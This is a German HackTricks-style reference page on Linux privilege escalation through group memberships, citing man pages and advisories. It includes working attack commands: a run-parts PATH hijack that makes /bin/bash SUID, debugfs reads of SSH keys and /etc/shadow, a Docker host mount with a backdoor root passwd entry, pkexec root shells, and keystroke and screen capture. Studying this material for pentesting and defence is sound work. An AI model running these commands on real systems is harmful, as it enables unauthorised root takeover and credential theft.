# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>Interessante Gruppen – Linux-Privilegienerweiterung

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Sudo-/Admin-Gruppen

### <span class="translation-source-anchor" id="pe---method-1"></span>**PE – Methode 1**

**Manchmal** enthält die Richtlinie eines Systems in **/etc/sudoers** (oder einer darin eingebundenen Datei) Einträge wie diese:<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

Das bedeutet, dass jeder Benutzer, auf den einer der beiden Einträge zutrifft, jeden Befehl als beliebiger Zielbenutzer über `sudo` ausführen darf (vorbehaltlich der übrigen Richtlinie).<sup>[[3]](#references)</sup>

In diesem Fall können Sie **einfach root werden, indem Sie Folgendes ausführen**:

```
sudo su
```

Wenn `sudo -l` einen eingeschränkten Aufruf von `adduser` zulässt, bei dem nur ein Benutzername angegeben wird, prüfen Sie, ob dabei eine gleichnamige primäre Gruppe angelegt wird, die noch nicht existiert. Ein neues Konto in dieser Gruppe kann Privilegien erhalten, wenn die wirksame sudoers-Richtlinie diese bereits für `%group` gewährt; überprüfen Sie sowohl das Verhalten beim Erstellen der Gruppe als auch die Gruppenregel, bevor Sie dies als Weg zur Privilegienerweiterung betrachten. Das Erstellen eines Kontos verändert das System. Prüfen Sie daher zuerst die Richtlinie.

### <span class="translation-source-anchor" id="pe---method-2"></span>PE – Methode 2

Suchen Sie alle SUID-Binärdateien und prüfen Sie, ob die Binärdatei **Pkexec** darunter ist:

```bash
find / -perm -4000 2>/dev/null
```

Wenn **pkexec eine SUID-Binärdatei ist**, kann es ein Programm nur dann als ein anderer Benutzer ausführen, wenn polkit die angeforderte Aktion autorisiert; das SUID-Bit allein garantiert keinen Root-Zugriff. Prüfen Sie die installierte Richtlinie und die Autorisierung der Zielsitzung, statt anzunehmen, dass die Mitgliedschaft in **sudo** oder **admin** ausreicht.<sup>[[4]](#references)[[5]](#references)</sup>

Für den separaten Angriffsweg [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt) prüfen Sie zunächst, ob `pkexec` eine ausführbare, **root gehörende SUID** -Datei ist. Eine installierte Binärdatei ohne dieses Bit ist nicht die in der Sicherheitsmeldung beschriebene lokale SUID-Privilegienerweiterung. Eine Versionsangabe des Upstream-Projekts ist lediglich ein erster Hinweis: Distributionen können [die Fehlerbehebung in ältere Paketversionen zurückportieren](https://ubuntu.com/security/CVE-2021-4034). Prüfen Sie daher das installierte Herstellerpaket und die Gegenmaßnahmen, bevor Sie die Version als verwundbar einstufen.

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) betrifft einen anderen polkit-Angriffsweg: ein Autorisierungsrennen über D-Bus, keinen SUID-Fehler in `pkexec`. Prüfen Sie das installierte polkit-Paket des Herstellers und ob eine erreichbare privilegierte D-Bus-Aktion eine sinnvolle Änderung bewirken kann. Ein Weg über die Kontoerstellung benötigt außerdem einen geeigneten Dienst wie AccountsService, und der Sudo-Zugriff einer neu angelegten Gruppe hängt von der wirksamen Sudo-Richtlinie ab. Eine gemeldete polkit-Version oder ein installierter Dienst allein ist nur ein möglicher Ansatzpunkt, insbesondere wenn Hersteller [Fehlerbehebungen zurückportieren](https://access.redhat.com/security/cve/cve-2021-3560). Die passive Erkundung sollte das Rennen nicht auslösen.

Bei Distributionen, die noch das ältere Backend Local Authority verwenden, prüfen Sie dessen Gruppenregeln mit:

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

Die relevanten Gruppennamen und Standardeinstellungen unterscheiden sich je nach Distribution; eine Gruppe ist hier nur dann nützlich, wenn sie in der lokalen Richtlinie aufgeführt ist.<sup>[[5]](#references)</sup>

Um **root zu werden, können Sie Folgendes ausführen**:

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

Wenn Sie versuchen, **pkexec** auszuführen, und diese **Fehlermeldung** erhalten:

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

In einer SSH-Sitzung ohne registrierten Authentifizierungsagenten kann `pkexec` mit dieser Fehlermeldung fehlschlagen, selbst wenn die Richtlinie die Aktion ansonsten erlauben würde; polkit dokumentiert `pkttyagent` als textbasierten Authentifizierungsagenten für Sitzungen ohne Desktop. Das genaue Verhalten hängt von Version und Distribution ab; überprüfen Sie daher die lokalen Richtlinien und die Agentenkonfiguration. Ein für betroffene NixOS-Versionen berichteter Workaround verwendet **2 verschiedene SSH-Sitzungen**.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

Eine ACL, die einem Konto den Zugriff auf `su` verweigert, regelt dieses ausführbare Programm, nicht aber jeden Weg zu einer vom Administrator autorisierten Aktion. Wenn Zugangsdaten eines Administrators unabhängig davon offengelegt wurden, prüfen Sie, ob eine separate Aktion wie das Starten eines vorübergehenden Systemdienstes über `systemd-run` gemäß der geltenden polkit-Richtlinie zulässig ist, welche Identität der Authentifizierungsagent akzeptiert und welche Identität der resultierende Dienst verwenden würde. [Polkit unterscheidet zwischen der Authentifizierung als Sitzungsinhaber und als Administrator](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), während [systemd-run beim Systemmanager einen vorübergehenden Dienst anfordern kann](https://systemd.io/CONTROL_GROUP_INTERFACE/). Ein Verlaufseintrag, ein installiertes Kommando oder eine lesbare Richtliniendatei allein belegt weder eine Berechtigung noch die Gültigkeit von Zugangsdaten; bei einer passiven Prüfung sollten weder Zugangsdaten eingegeben noch eine Unit gestartet werden.

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Wheel-Gruppe

Manchmal kann eine sudoers-Richtlinie auch diesen Eintrag enthalten:

```
%wheel	ALL=(ALL:ALL) ALL
```

Das bedeutet, dass jeder von diesem Eintrag erfasste Benutzer über `sudo` jeden Befehl als beliebiger Zielbenutzer ausführen kann (vorbehaltlich der übrigen Richtlinie).<sup>[[3]](#references)</sup>

Wenn dies der Fall ist, können Sie **einfach Folgendes ausführen, um Root zu werden**:

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Shadow-Gruppe

Auf Systemen, deren Berechtigungen dies erlauben, können Benutzer in der Gruppe **shadow** **/etc/shadow** **lesen**; überprüfen Sie die tatsächlichen Zugriffsrechte und ACLs auf dem Zielsystem:<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

Lesen Sie also die Datei und versuchen Sie, **einige Hashes zu knacken**.

Kurzer Hinweis zum Kontostatus beim Einordnen von Hashes:
- Einträge mit `!` oder `*` erlauben im Allgemeinen keine interaktive Anmeldung mit einem Passwort.
- `!hash` bedeutet, dass das Passwort gesperrt wurde; die verbleibenden Zeichen stehen für das Passwortfeld, bevor es gesperrt wurde.
- Ein Feld mit `*` ist kein gültiger `crypt(3)`-Hash und verhindert die Anmeldung mit einem UNIX-Passwort; leiten Sie daraus nicht ab, ob zuvor ein Passwort gesetzt war.
Dies ist für die Kontoklassifizierung nützlich, selbst wenn eine direkte Anmeldung blockiert ist.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Staff-Gruppe

**staff**: Ermöglicht Benutzern, lokale Änderungen am System (`/usr/local`) vorzunehmen, ohne Root-Rechte zu benötigen (beachten Sie, dass sich ausführbare Dateien in `/usr/local/bin` im PATH aller Benutzer befinden und gleichnamige ausführbare Dateien in `/bin` und `/usr/bin` „überschreiben“ können). Vergleichen Sie dies mit der Gruppe „adm“, die eher mit Überwachung und Sicherheit zu tun hat.<sup>[[2]](#references)[[7]](#references)</sup>

Bei Debian-Konfigurationen, in denen `/usr/local/bin` in `PATH` vor `/usr/bin` steht (wie in den folgenden Beispielen), wird ein nicht vollständig qualifizierter Befehl zuerst auf die Kopie in `/usr/local/bin` aufgelöst; überprüfen Sie den tatsächlich geltenden `PATH` auf dem Zielsystem.

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Wenn ein privilegierter Prozess einen nicht vollständig qualifizierten Befehl über ein beschreibbares `/usr/local/bin` auflöst, kann das Ersetzen dieses Befehls mit den Rechten des Prozesses ausgeführt werden; überprüfen Sie vor dem Testen den tatsächlichen Pfad und Auslöser.

Auf Ubuntu-Systemen führt `pam_motd` bei der Anmeldung als Root ausführbare Skripte über `run-parts --lsbsysinit` aus; Cron-Aufträge können ebenfalls `run-parts` verwenden, dies hängt jedoch von Distribution und Konfiguration ab.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

Bei einer neuen SSH-Anmeldung kann `pspy` dabei helfen, zu bestätigen, ob dieser Pfad auf dem Zielsystem tatsächlich aufgerufen wird; damit lassen sich Prozessbefehlszeilen auch ohne Root-Rechte beobachten.<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Exploit**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Gruppe „disk“

Die Mitgliedschaft in der Gruppe **disk** kann direkten Zugriff auf Blockgeräte ermöglichen und ist oft **fast gleichbedeutend mit Root-Zugriff**; Debian beschreibt sie als weitgehend gleichwertig mit Root-Rechten. Überprüfen Sie jedoch die tatsächlichen Geräterechtigungen und die Speicherstruktur auf dem Zielsystem.<sup>[[7]](#references)</sup>

Zu den üblichen Gerätepfaden gehört `/dev/sd*`, NVMe und andere Speicherlayouts verwenden jedoch andere Namen.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs` arbeitet mit ext2-/ext3-/ext4-Dateisystemen. Pfade wie `/root` und `/etc/shadow` oben bezeichnen Dateien innerhalb des geöffneten Dateisystems, während das zweite Argument von `dump` einen Ausgabepfad auf dem nativen Dateisystem angibt.<sup>[[8]](#references)</sup> Zum Beispiel: Damit wird `/tmp/asd1.txt` aus dem geöffneten Dateisystem nach `/tmp/asd2.txt` auf dem nativen Dateisystem extrahiert:

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

Die Option `-w` öffnet das Dateisystem mit Lese- und Schreibzugriff, und der Befehl `write` kopiert eine native Datei in das geöffnete Dateisystem. Verwenden Sie ihn nicht auf einem eingebundenen, laufenden Dateisystem, da direkte Änderungen es beschädigen können. Arbeiten Sie möglichst mit einem Offline-Abbild.<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Gruppe „video“

Mit dem Befehl `w` können Sie herausfinden, **wer am System angemeldet ist** . Er zeigt eine Ausgabe wie die folgende an.<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

Der Eintrag **tty1** bezeichnet die erste virtuelle Linux-Konsole; für sich genommen beweist er nicht, dass sich eine Person physisch am Rechner befindet, insbesondere nicht in Containern oder anderen Umgebungen.<sup>[[21]](#references)</sup>

Auf Systemen, die ein lesbares Framebuffer-Gerät bereitstellen, kann die Mitgliedschaft in der Gruppe **video** Zugriff auf dieses Gerät gewähren. Die Linux-Framebuffer-Schnittstelle dokumentiert `/dev/fb0` als lesbares Speichergerät, dessen Inhalt für eine Bildschirmaufnahme kopiert werden kann. Der Pfad `/sys/class/graphics/fb0/virtual_size` ist nur verfügbar, wenn dieses fbdev-sysfs-Attribut vorhanden ist, prüfen Sie daher zuerst das Zielsystem.<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

Falls die installierte Version von **GIMP** einen Import für Rohdaten bereitstellt, öffnen Sie **`screen.raw`** damit. Unterstützung und Bedienelemente unterscheiden sich je nach Version und Plug-in.<sup>[[22]](#references)</sup>

![Gruppe „disk“ – Gruppe „video“: Zum Öffnen des Rohbilds können Sie GIMP verwenden. Wählen Sie die Datei screen.raw und als Dateityp „Rohbilddaten“ aus.](<../../../images/image (463).png>)

Legen Sie Breite und Höhe passend zur Framebuffer-Geometrie fest. Probieren Sie die verfügbaren Pixelformate/Bildtypen aus, bis die Ausgabe lesbar ist.<sup>[[9]](#references)</sup>

![Gruppe „disk“ – Gruppe „video“: Ändern Sie anschließend Breite und Höhe auf die Bildschirmwerte und probieren Sie verschiedene Bildtypen aus. Wählen Sie denjenigen aus, der den Bildschirminhalt am besten darstellt.](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Gruppe „input“

Auf Systemen, auf denen die Gruppe `input` Lesezugriff auf Tastatur-Ereignisgeräte gewährt, können Mitglieder rohe Tastatureingaben von diesem Gerät beobachten. Prüfen Sie zuerst die tatsächlichen Zugriffsrechte und ACLs: Eine aktive lokale Sitzung kann stattdessen über eine `uaccess`-ACL Zugriff erhalten, und allein der Gruppenname garantiert keinen Zugriff.<sup>[[23]](#references)[[24]](#references)</sup>

Ermitteln Sie den `eventX`-Handler der Tastatur und bestätigen Sie, dass das aktuelle Konto dessen Gerätedatei lesen kann. Überwachen Sie dann mit `evtest` einen kurzen, autorisierten Test. Verwenden Sie **nicht** die Option `--grab`: Sie gewährt exklusiven Zugriff und kann verhindern, dass andere Anwendungen Eingaben empfangen.<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY` meldet Tastencodes statt fertigem Text: Der Wert `1` bedeutet Drücken, `0` Loslassen und `2` Wiederholung. Dadurch können Tastenanschläge offengelegt werden, die in einer anderen Sitzung über dieselbe physische Tastatur eingegeben wurden, einschließlich Zugangsdaten. Dies allein verschafft jedoch keinen Root-Zugriff. Ein Desktop-Compositor hebt den Zugriff auf den rohen Gerätedateiknoten nicht auf.<sup>[[25]](#references)</sup>

Weitere Informationen zu Identitäts- und Sitzungsprüfungen finden Sie unter [Benutzer und Sitzungen](../user-and-session-triage.md).

## <span class="translation-source-anchor" id="root-group"></span>Root-Gruppe

Die Mitgliedschaft in der Gruppe **root** verleiht nicht die UID von Root. Gruppenschreibbare Dateien im Besitz von `root` können jedoch relevant sein, wenn privilegierte Dienste oder Bibliotheken sie verwenden. Überprüfen Sie die tatsächlichen Dateiberechtigungen und die Verwendung der Datei, bevor Sie sie als möglichen Pfad zur Rechteausweitung einstufen.

**Prüfen Sie, welche Dateien Mitglieder der Root-Gruppe ändern können**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Docker-Gruppe

Die Mitgliedschaft in der Gruppe `docker` gewährt bei standardmäßigen Rootful-Installationen Zugriff auf Root-Ebene auf den Docker-Daemon. Da Bind-Mounts standardmäßig Lese- und Schreibzugriff erlauben, kann ein Benutzer, der diesen Daemon steuern kann, das Host-Root-Verzeichnis `/` in einen Container einbinden und Hostdateien ändern. Dadurch erhält er effektiv Root-Rechte auf dem Host.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

Die Gruppenmitgliedschaft kann zwischen `/etc/group`, `/etc/gshadow` und dem aktuellen Prozesstoken abweichen. Wenn ein Benutzer in `id -nG` nicht aufgeführt ist, aber `newgrp docker` erfolgreich ist, prüfen Sie, welche Gruppe `id` in der neuen Shell anzeigt, und testen Sie, ob der Docker-Socket tatsächlich beschreibbar ist und einen Rootful-Daemon bedient. Der Gruppenname allein belegt keine Kontrolle über den Host. Begrenzen Sie jede automatisierte `newgrp`-Abfrage, damit eine Passwortabfrage die Ermittlung nicht aufhält.

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

Wenn Ihnen schließlich keiner der obigen Vorschläge zusagt oder sie aus irgendeinem Grund nicht funktionieren (Docker-API-Firewall?), können Sie immer versuchen, wie hier beschrieben **einen privilegierten Container auszuführen und daraus auszubrechen** :

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

Wenn Sie Schreibberechtigungen für den Docker-Socket haben, lesen Sie [**diesen Beitrag zur Rechteausweitung durch Ausnutzen des Docker-Sockets**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket).

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>lxc/lxd-Gruppe

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>adm-Gruppe

In der Regel haben **Mitglieder** der Gruppe **`adm`** die Berechtigung, Protokolldateien unter _/var/log/_ zu **lesen** .\
Wenn Sie also einen Benutzer dieser Gruppe kompromittiert haben, sollten Sie sich unbedingt die **Protokolle ansehen**.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>backup-, operator-, lp- und mail-Gruppen

Diese Gruppen haben dienst- und distributionsspezifische Bedeutungen. Debian dokumentiert `backup` für delegierte Sicherungs- und Wiederherstellungsaufgaben, `lp` für Drucker-Daemons und `mail` für `/var/mail`. Überprüfen Sie daher die lokalen Berechtigungen, bevor Sie die Mitgliedschaft als möglichen Pfad zur Rechteausweitung betrachten.<sup>[[7]](#references)</sup>

Sie sind häufig eher Vektoren zur **Suche nach Zugangsdaten** als direkte Wege zu Root-Rechten:
- **backup**: Kann Archive mit Konfigurationen, Schlüsseln, Datenbank-Dumps oder Tokens zugänglich machen.
- **operator**: Plattformabhängiger operativer Zugriff, durch den sensible Laufzeitdaten offengelegt werden können.
- **lp**: Druckwarteschlangen und Spool-Dateien können Dokumentinhalte enthalten.
- **mail**: Mail-Spool-Dateien können Links zum Zurücksetzen von Zugangsdaten, Einmalpasswörter und interne Zugangsdaten offenlegen.

Behandeln Sie eine Mitgliedschaft hier als kritischen Fund im Zusammenhang mit der Offenlegung hochwertiger Daten und prüfen Sie die Wiederverwendung von Passwörtern/Tokens.

## <span class="translation-source-anchor" id="auth-group"></span>Authentifizierungsgruppe

Unter OpenBSD gehört `/etc/skey`, wenn S/Key konfiguriert ist, `root:auth`, und für den Zugriff auf die Datensätze ist die Gruppe `auth` erforderlich; YubiKey-Datensätze werden unter `/var/db/yubikey` gespeichert.<sup>[[16]](#references)[[17]](#references)</sup> Eine anfällige OpenBSD-6.6-Konfiguration mit aktiviertem S/Key oder YubiKey ermöglichte es lokalen Benutzern mit `auth`-Berechtigungen, Root-Rechte zu erlangen; Qualys dokumentiert die Voraussetzungen und die Exploit-Kette; der verlinkte PoC setzt sie um.<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [pkexec/pkttyagent-Authentifizierung ohne grafische Sitzung (NixOS-Problem Nr. 18012)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [SystemGroups – Debian-Wiki](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) – sudo – Debian-Manpages](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec – polkit-Referenzhandbuch](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit – polkit-Referenzhandbuch](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) – Linux-Manpage](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Debian-Handbuch zur Absicherung](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) – Linux-Manpage](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [Das Framebuffer-Gerät – Linux-Kernel-Dokumentation](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) – Ubuntu-Manpages](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) – Debian-Manpages](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy – unprivilegiertes Ausspähen von Linux-Prozessen](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [Docker als Nicht-Root-Benutzer verwalten](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [Container ausführen – Docker-Dokumentation](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) – OpenBSD-Manpages](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) – OpenBSD-Manpages](https://man.openbsd.org/login_yubikey.8)
- [18] [Authentifizierungsschwachstellen in OpenBSD – Qualys-Sicherheitswarnung](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot – lokaler Exploit-PoC](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) – Linux-Manpage](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Linux: zugewiesene Geräte (Version 4.x+)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [Bildimport und -export — GIMP-Dokumentation](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [Hinweise zu Berechtigungen für das beep-Gerät — Debian Sources](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — systemd-Handbuch](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [Eingabeereigniscodes — Linux-Kernel-Dokumentation](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — Debian-Manpages](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
